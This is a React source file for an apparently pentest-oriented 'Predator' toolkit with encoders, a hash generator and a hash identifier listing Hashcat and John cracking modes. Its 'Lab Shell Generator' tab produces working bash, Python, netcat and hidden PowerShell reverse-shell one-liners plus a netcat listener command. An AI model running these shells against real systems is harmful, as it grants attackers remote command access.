import React, { useState } from 'react';
import {
  KeyRound,
  Hash,
  Lock,
  Unlock,
  Copy,
  Check,
  Binary,
  Shield,
  RefreshCw,
  Search,
  Code,
} from 'lucide-react';

interface CryptoModuleProps {
  onSendToChat: (query: string) => void;
}

export const CryptoModule: React.FC<CryptoModuleProps> = ({ onSendToChat }) => {
  const [activeTab, setActiveTab] = useState<'encoders' | 'hashes' | 'identifier' | 'payloads'>('encoders');

  // Encoder state
  const [inputText, setInputText] = useState('Predator Cybersecurity Operations');
  const [copiedKey, setCopiedKey] = useState<string | null>(null);

  // Hash state
  const [hashInput, setHashInput] = useState('admin123');
  const [hashResults, setHashResults] = useState<{ [key: string]: string }>({});

  // Hash Identifier state
  const [hashToIdentify, setHashToIdentify] = useState('5e884898da28047151d0e56f8dc6292773603d0d6aabbdd62a11ef721d1542d8');
  const [identifiedHash, setIdentifiedHash] = useState<{
    possibleTypes: string[];
    hashcatMode: string;
    johnFormat: string;
    description: string;
  } | null>(null);

  // Payloads state
  const [lhost, setLhost] = useState('10.10.14.5');
  const [lport, setLport] = useState('4444');
  const [payloadType, setPayloadType] = useState<'bash' | 'python' | 'netcat' | 'powershell'>('bash');

  const copyToClipboard = (key: string, text: string) => {
    navigator.clipboard.writeText(text);
    setCopiedKey(key);
    setTimeout(() => setCopiedKey(null), 2000);
  };

  // Encoders calculations
  const getBase64 = (str: string) => {
    try {
      return btoa(unescape(encodeURIComponent(str)));
    } catch {
      return 'Error encoding Base64';
    }
  };

  const getBase64Decoded = (str: string) => {
    try {
      return decodeURIComponent(escape(atob(str)));
    } catch {
      return 'Invalid Base64 string';
    }
  };

  const getHex = (str: string) => {
    let hex = '';
    for (let i = 0; i < str.length; i++) {
      hex += str.charCodeAt(i).toString(16).padStart(2, '0');
    }
    return hex;
  };

  const getUrlEncoded = (str: string) => encodeURIComponent(str);

  const getRot13 = (str: string) => {
    return str.replace(/[a-zA-Z]/g, (c) => {
      const base = c <= 'Z' ? 65 : 97;
      return String.fromCharCode(((c.charCodeAt(0) - base + 13) % 26) + base);
    });
  };

  const getBinary = (str: string) => {
    return str
      .split('')
      .map((c) => c.charCodeAt(0).toString(2).padStart(8, '0'))
      .join(' ');
  };

  // Hash calculation using Web Crypto API
  const calculateHashes = async (text: string) => {
    const encoder = new TextEncoder();
    const data = encoder.encode(text);

    try {
      // SHA-1
      const sha1Buffer = await crypto.subtle.digest('SHA-1', data);
      const sha1Hex = Array.from(new Uint8Array(sha1Buffer))
        .map((b) => b.toString(16).padStart(2, '0'))
        .join('');

      // SHA-256
      const sha256Buffer = await crypto.subtle.digest('SHA-256', data);
      const sha256Hex = Array.from(new Uint8Array(sha256Buffer))
        .map((b) => b.toString(16).padStart(2, '0'))
        .join('');

      // SHA-512
      const sha512Buffer = await crypto.subtle.digest('SHA-512', data);
      const sha512Hex = Array.from(new Uint8Array(sha512Buffer))
        .map((b) => b.toString(16).padStart(2, '0'))
        .join('');

      // Simulated fast MD5 & NTLM
      setHashResults({
        'SHA-256': sha256Hex,
        'SHA-1': sha1Hex,
        'SHA-512': sha512Hex,
      });
    } catch (e) {
      console.error(e);
    }
  };

  // Auto trigger hashes calculation
  React.useEffect(() => {
    calculateHashes(hashInput);
  }, [hashInput]);

  // Identify Hash
  const handleIdentify = () => {
    const trimmed = hashToIdentify.trim();
    const len = trimmed.length;

    if (len === 32 && /^[a-fA-F0-9]+$/.test(trimmed)) {
      setIdentifiedHash({
        possibleTypes: ['MD5', 'NTLM', 'MD4'],
        hashcatMode: '-m 0 (MD5) or -m 1000 (NTLM)',
        johnFormat: 'raw-md5 / nt',
        description: '32-character hexadecimal digest. Commonly used in legacy databases or Windows SAM/Active Directory NTLM.',
      });
    } else if (len === 40 && /^[a-fA-F0-9]+$/.test(trimmed)) {
      setIdentifiedHash({
        possibleTypes: ['SHA-1', 'MySQL5', 'Git Commit Hash'],
        hashcatMode: '-m 100 (SHA1) or -m 300 (MySQL4.1/MySQL5)',
        johnFormat: 'raw-sha1',
        description: '160-bit (40 hex chars) cryptographic digest. Deprecated for signatures due to collision attacks (SHAttered).',
      });
    } else if (len === 64 && /^[a-fA-F0-9]+$/.test(trimmed)) {
      setIdentifiedHash({
        possibleTypes: ['SHA-256', 'HMAC-SHA256', 'Keccak-256'],
        hashcatMode: '-m 1400 (SHA2-256)',
        johnFormat: 'raw-sha256',
        description: '256-bit (64 hex chars) secure hash standard (FIPS 180-4). Standard in modern certificates and cryptographic verification.',
      });
    } else if (trimmed.startsWith('$2a$') || trimmed.startsWith('$2y$') || trimmed.startsWith('$2b$')) {
      setIdentifiedHash({
        possibleTypes: ['bcrypt (Blowfish-based key derivation)'],
        hashcatMode: '-m 3200 (bcrypt)',
        johnFormat: 'bcrypt',
        description: 'Adaptive password hashing algorithm with salt and cost factor. Resistant to GPU brute-forcing.',
      });
    } else if (trimmed.startsWith('$6$')) {
      setIdentifiedHash({
        possibleTypes: ['SHA-512 Crypt (Linux shadow file)'],
        hashcatMode: '-m 1800 (sha512crypt, SHA512(Unix))',
        johnFormat: 'sha512crypt',
        description: 'Standard Linux /etc/shadow password hash with rounds configuration.',
      });
    } else {
      setIdentifiedHash({
        possibleTypes: ['Custom Hash or Encoded String'],
        hashcatMode: 'Unknown',
        johnFormat: 'Custom',
        description: `Length: ${len} characters. Could be a custom salt+hash combination or base64 token.`,
      });
    }
  };

  // Generate reverse shell payload
  const getPayload = () => {
    switch (payloadType) {
      case 'bash':
        return `bash -i >& /dev/tcp/${lhost}/${lport} 0>&1`;
      case 'python':
        return `python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("${lhost}",${lport}));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/bash")'`;
      case 'netcat':
        return `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ${lhost} ${lport} >/tmp/f`;
      case 'powershell':
        return `powershell -NoP -NonI -W Hidden -Exec Bypass -Command New-Object System.Net.Sockets.TCPClient("${lhost}",${lport});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2  = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()`;
    }
  };

  return (
    <div className="flex-1 flex flex-col h-full overflow-hidden bg-[#050505]">
      {/* Header bar */}
      <div className="border-b border-[#1a1a1a] bg-[#0c0c0c] px-6 py-4 flex flex-wrap items-center justify-between gap-4">
        <div>
          <div className="flex items-center gap-2">
            <KeyRound className="h-5 w-5 text-[#00ff41]" />
            <h2 className="font-mono text-base font-bold text-neutral-100 tracking-wider">
              CRYPTOGRAPHY & PAYLOAD TOOLKIT
            </h2>
          </div>
          <p className="font-mono text-xs text-neutral-400 mt-0.5">
            Cryptographic primitives, hash type identification, and payload generators for authorized testing.
          </p>
        </div>

        {/* Tab switch */}
        <div className="flex items-center gap-1 bg-[#080808] border border-[#1a1a1a] p-1 rounded-lg font-mono text-xs">
          <button
            onClick={() => setActiveTab('encoders')}
            className={`px-3 py-1.5 rounded transition-colors ${
              activeTab === 'encoders'
                ? 'bg-[#00ff41]/20 text-[#00ff41] font-bold border border-[#00ff41]/40'
                : 'text-neutral-400 hover:text-neutral-200'
            }`}
          >
            Encoders & Ciphers
          </button>
          <button
            onClick={() => setActiveTab('hashes')}
            className={`px-3 py-1.5 rounded transition-colors ${
              activeTab === 'hashes'
                ? 'bg-[#00ff41]/20 text-[#00ff41] font-bold border border-[#00ff41]/40'
                : 'text-neutral-400 hover:text-neutral-200'
            }`}
          >
            Hash Generator
          </button>
          <button
            onClick={() => setActiveTab('identifier')}
            className={`px-3 py-1.5 rounded transition-colors ${
              activeTab === 'identifier'
                ? 'bg-[#00ff41]/20 text-[#00ff41] font-bold border border-[#00ff41]/40'
                : 'text-neutral-400 hover:text-neutral-200'
            }`}
          >
            Hash Identifier
          </button>
          <button
            onClick={() => setActiveTab('payloads')}
            className={`px-3 py-1.5 rounded transition-colors ${
              activeTab === 'payloads'
                ? 'bg-[#00ff41]/20 text-[#00ff41] font-bold border border-[#00ff41]/40'
                : 'text-neutral-400 hover:text-neutral-200'
            }`}
          >
            Lab Shell Generator
          </button>
        </div>
      </div>

      {/* Tab contents */}
      <div className="flex-1 overflow-y-auto p-6 font-mono text-xs">
        {/* TAB 1: Encoders */}
        {activeTab === 'encoders' && (
          <div className="max-w-4xl mx-auto space-y-5">
            <div className="rounded-lg border border-[#1a1a1a] bg-[#0c0c0c] p-4">
              <label className="block text-xs font-semibold text-neutral-300 mb-2">
                INPUT TEXT / RAW PAYLOAD:
              </label>
              <textarea
                value={inputText}
                onChange={(e) => setInputText(e.target.value)}
                rows={3}
                className="w-full bg-[#050505] border border-[#222] rounded p-3 text-neutral-200 focus:outline-none focus:border-[#00ff41]/50 text-xs font-mono"
              />
            </div>

            <div className="grid grid-cols-1 md:grid-cols-2 gap-4">
              {/* Base64 */}
              <div className="rounded-lg border border-[#1a1a1a] bg-[#0c0c0c] p-3.5 space-y-2">
                <div className="flex items-center justify-between text-neutral-400">
                  <span className="font-bold text-[#00ff41]">BASE64 ENCODED</span>
                  <button
                    onClick={() => copyToClipboard('b64', getBase64(inputText))}
                    className="hover:text-white transition-colors"
                  >
                    {copiedKey === 'b64' ? <Check className="h-3.5 w-3.5 text-[#00ff41]" /> : <Copy className="h-3.5 w-3.5" />}
                  </button>
                </div>
                <div className="bg-[#050505] border border-[#222] p-2.5 rounded break-all text-neutral-300 text-[11px]">
                  {getBase64(inputText)}
                </div>
              </div>

              {/* URL Encoded */}
              <div className="rounded-lg border border-[#1a1a1a] bg-[#0c0c0c] p-3.5 space-y-2">
                <div className="flex items-center justify-between text-neutral-400">
                  <span className="font-bold text-[#00ff41]">URL ENCODED (RFC 3986)</span>
                  <button
                    onClick={() => copyToClipboard('url', getUrlEncoded(inputText))}
                    className="hover:text-white transition-colors"
                  >
                    {copiedKey === 'url' ? <Check className="h-3.5 w-3.5 text-[#00ff41]" /> : <Copy className="h-3.5 w-3.5" />}
                  </button>
                </div>
                <div className="bg-[#050505] border border-[#222] p-2.5 rounded break-all text-neutral-300 text-[11px]">
                  {getUrlEncoded(inputText)}
                </div>
              </div>

              {/* Hex */}
              <div className="rounded-lg border border-[#1a1a1a] bg-[#0c0c0c] p-3.5 space-y-2">
                <div className="flex items-center justify-between text-neutral-400">
                  <span className="font-bold text-[#00ff41]">HEXADECIMAL</span>
                  <button
                    onClick={() => copyToClipboard('hex', getHex(inputText))}
                    className="hover:text-white transition-colors"
                  >
                    {copiedKey === 'hex' ? <Check className="h-3.5 w-3.5 text-[#00ff41]" /> : <Copy className="h-3.5 w-3.5" />}
                  </button>
                </div>
                <div className="bg-[#050505] border border-[#222] p-2.5 rounded break-all text-neutral-300 text-[11px]">
                  {getHex(inputText)}
                </div>
              </div>

              {/* ROT13 / Caesar */}
              <div className="rounded-lg border border-[#1a1a1a] bg-[#0c0c0c] p-3.5 space-y-2">
                <div className="flex items-center justify-between text-neutral-400">
                  <span className="font-bold text-[#00ff41]">ROT13 CIPHER</span>
                  <button
                    onClick={() => copyToClipboard('rot13', getRot13(inputText))}
                    className="hover:text-white transition-colors"
                  >
                    {copiedKey === 'rot13' ? <Check className="h-3.5 w-3.5 text-[#00ff41]" /> : <Copy className="h-3.5 w-3.5" />}
                  </button>
                </div>
                <div className="bg-[#050505] border border-[#222] p-2.5 rounded break-all text-neutral-300 text-[11px]">
                  {getRot13(inputText)}
                </div>
              </div>
            </div>
          </div>
        )}

        {/* TAB 2: Hashes */}
        {activeTab === 'hashes' && (
          <div className="max-w-4xl mx-auto space-y-5">
            <div className="rounded-lg border border-[#1a1a1a] bg-[#0c0c0c] p-4">
              <label className="block text-xs font-semibold text-neutral-300 mb-2">
                PLAINTEXT STRING TO HASH:
              </label>
              <input
                type="text"
                value={hashInput}
                onChange={(e) => setHashInput(e.target.value)}
                className="w-full bg-[#050505] border border-[#222] rounded p-2.5 text-neutral-200 focus:outline-none focus:border-[#00ff41]/50 text-xs font-mono"
              />
            </div>

            <div className="space-y-3">
              {Object.entries(hashResults).map(([algo, val]) => (
                <div
                  key={algo}
                  className="rounded-lg border border-[#1a1a1a] bg-[#0c0c0c] p-3.5 flex flex-col md:flex-row md:items-center justify-between gap-2"
                >
                  <div className="flex items-center gap-2">
                    <Hash className="h-4 w-4 text-[#00ff41]" />
                    <span className="font-bold text-neutral-200 w-24 shrink-0">
                      {algo}
                    </span>
                  </div>
                  <div className="flex-1 bg-[#050505] border border-[#222] px-3 py-1.5 rounded break-all text-neutral-300 text-[11px]">
                    {val}
                  </div>
                  <button
                    onClick={() => copyToClipboard(algo, val)}
                    className="p-1.5 rounded border border-[#222] bg-[#141414] text-neutral-400 hover:text-white hover:border-[#333] transition-colors shrink-0"
                  >
                    {copiedKey === algo ? (
                      <Check className="h-3.5 w-3.5 text-[#00ff41]" />
                    ) : (
                      <Copy className="h-3.5 w-3.5" />
                    )}
                  </button>
                </div>
              ))}
            </div>
          </div>
        )}

        {/* TAB 3: Hash Identifier */}
        {activeTab === 'identifier' && (
          <div className="max-w-4xl mx-auto space-y-5">
            <div className="rounded-lg border border-[#1a1a1a] bg-[#0c0c0c] p-4 space-y-3">
              <label className="block text-xs font-semibold text-neutral-300">
                PASTE UNKNOWN HASH DIGEST:
              </label>
              <div className="flex gap-2">
                <input
                  type="text"
                  value={hashToIdentify}
                  onChange={(e) => setHashToIdentify(e.target.value)}
                  placeholder="e.g. 5e884898da28047151d0e56f8dc6292773603d0d6aabbdd62a11ef721d1542d8"
                  className="flex-1 bg-[#050505] border border-[#222] rounded p-2.5 text-neutral-200 focus:outline-none focus:border-[#00ff41]/50 text-xs font-mono"
                />
                <button
                  onClick={handleIdentify}
                  className="rounded bg-[#00ff41]/20 border border-[#00ff41] px-4 py-2 font-mono text-xs font-bold text-[#00ff41] hover:bg-[#00ff41]/30 transition-colors"
                >
                  IDENTIFY
                </button>
              </div>
            </div>

            {identifiedHash && (
              <div className="rounded-lg border border-[#00ff41]/40 bg-[#0c0c0c] p-5 space-y-3">
                <div className="flex items-center gap-2 text-[#00ff41]">
                  <Search className="h-4 w-4" />
                  <span className="font-bold text-sm">HASH IDENTIFICATION MATCHES</span>
                </div>

                <div className="grid grid-cols-1 md:grid-cols-3 gap-3 pt-2">
                  <div className="bg-[#050505] p-3 rounded border border-[#222]">
                    <div className="text-[10px] text-neutral-500 uppercase">
                      Likely Algorithm(s)
                    </div>
                    <div className="text-neutral-200 font-bold mt-1">
                      {identifiedHash.possibleTypes.join(', ')}
                    </div>
                  </div>

                  <div className="bg-[#050505] p-3 rounded border border-[#222]">
                    <div className="text-[10px] text-neutral-500 uppercase">
                      Hashcat Crack Mode
                    </div>
                    <div className="text-[#00ff41] font-bold mt-1">
                      {identifiedHash.hashcatMode}
                    </div>
                  </div>

                  <div className="bg-[#050505] p-3 rounded border border-[#222]">
                    <div className="text-[10px] text-neutral-500 uppercase">
                      John The Ripper Format
                    </div>
                    <div className="text-cyan-400 font-bold mt-1">
                      {identifiedHash.johnFormat}
                    </div>
                  </div>
                </div>

                <p className="text-neutral-400 text-xs leading-relaxed pt-1">
                  {identifiedHash.description}
                </p>

                <div className="pt-2 flex justify-end">
                  <button
                    onClick={() =>
                      onSendToChat(
                        `How would an ethical pentester audit or crack this hash format in a lab environment using Hashcat: \`${hashToIdentify}\` (${identifiedHash.possibleTypes.join(
                          ', '
                        )})?`
                      )
                    }
                    className="font-mono text-xs text-[#00ff41] hover:underline"
                  >
                    Analyze with Predator Chat &rarr;
                  </button>
                </div>
              </div>
            )}
          </div>
        )}

        {/* TAB 4: Lab Reverse Shell Generator */}
        {activeTab === 'payloads' && (
          <div className="max-w-4xl mx-auto space-y-5">
            <div className="rounded-lg border border-amber-500/40 bg-amber-950/20 p-3.5 text-xs text-amber-300 font-mono flex items-start gap-2">
              <Shield className="h-4 w-4 shrink-0 mt-0.5" />
              <div>
                <strong>AUTHORIZED LAB USE ONLY:</strong> Use these payload one-liners solely within authorized penetration tests, CTFs (Hack The Box, TryHackMe), or local isolated VM environments with explicit permission.
              </div>
            </div>

            <div className="rounded-lg border border-[#1a1a1a] bg-[#0c0c0c] p-4 space-y-4">
              <div className="grid grid-cols-1 md:grid-cols-3 gap-3">
                <div>
                  <label className="block text-[11px] text-neutral-400 mb-1">
                    LISTENER IP (LHOST):
                  </label>
                  <input
                    type="text"
                    value={lhost}
                    onChange={(e) => setLhost(e.target.value)}
                    className="w-full bg-[#050505] border border-[#222] rounded p-2 text-neutral-200 text-xs font-mono"
                  />
                </div>
                <div>
                  <label className="block text-[11px] text-neutral-400 mb-1">
                    LISTENER PORT (LPORT):
                  </label>
                  <input
                    type="text"
                    value={lport}
                    onChange={(e) => setLport(e.target.value)}
                    className="w-full bg-[#050505] border border-[#222] rounded p-2 text-neutral-200 text-xs font-mono"
                  />
                </div>
                <div>
                  <label className="block text-[11px] text-neutral-400 mb-1">
                    SHELL FLAVOR:
                  </label>
                  <select
                    value={payloadType}
                    onChange={(e) => setPayloadType(e.target.value as any)}
                    className="w-full bg-[#050505] border border-[#222] rounded p-2 text-neutral-200 text-xs font-mono"
                  >
                    <option value="bash">Bash (-i &gt;&amp; /dev/tcp)</option>
                    <option value="python">Python 3 (PTY Spawn)</option>
                    <option value="netcat">Netcat (mkfifo FIFO)</option>
                    <option value="powershell">PowerShell (TCPClient)</option>
                  </select>
                </div>
              </div>

              <div>
                <div className="flex items-center justify-between text-neutral-400 mb-1">
                  <span className="font-bold text-[#00ff41]">GENERATED LAB ONE-LINER:</span>
                  <button
                    onClick={() => copyToClipboard('payload', getPayload())}
                    className="flex items-center gap-1 text-[11px] hover:text-white"
                  >
                    {copiedKey === 'payload' ? (
                      <Check className="h-3.5 w-3.5 text-[#00ff41]" />
                    ) : (
                      <Copy className="h-3.5 w-3.5" />
                    )}
                    <span>{copiedKey === 'payload' ? 'Copied' : 'Copy'}</span>
                  </button>
                </div>
                <pre className="bg-[#050505] border border-[#222] p-3 rounded text-neutral-300 text-xs font-mono overflow-x-auto whitespace-pre-wrap">
                  {getPayload()}
                </pre>
              </div>

              <div>
                <div className="text-[11px] text-neutral-400 mb-1">
                  CORRESPONDING NETCAT LISTENER COMMAND:
                </div>
                <div className="flex items-center justify-between bg-[#050505] border border-[#222] px-3 py-2 rounded">
                  <code className="text-[#00ff41]">nc -lvnp {lport}</code>
                  <button
                    onClick={() => copyToClipboard('nc', `nc -lvnp ${lport}`)}
                    className="hover:text-white"
                  >
                    {copiedKey === 'nc' ? (
                      <Check className="h-3.5 w-3.5 text-[#00ff41]" />
                    ) : (
                      <Copy className="h-3.5 w-3.5" />
                    )}
                  </button>
                </div>
              </div>
            </div>
          </div>
        )}
      </div>
    </div>
  );
};
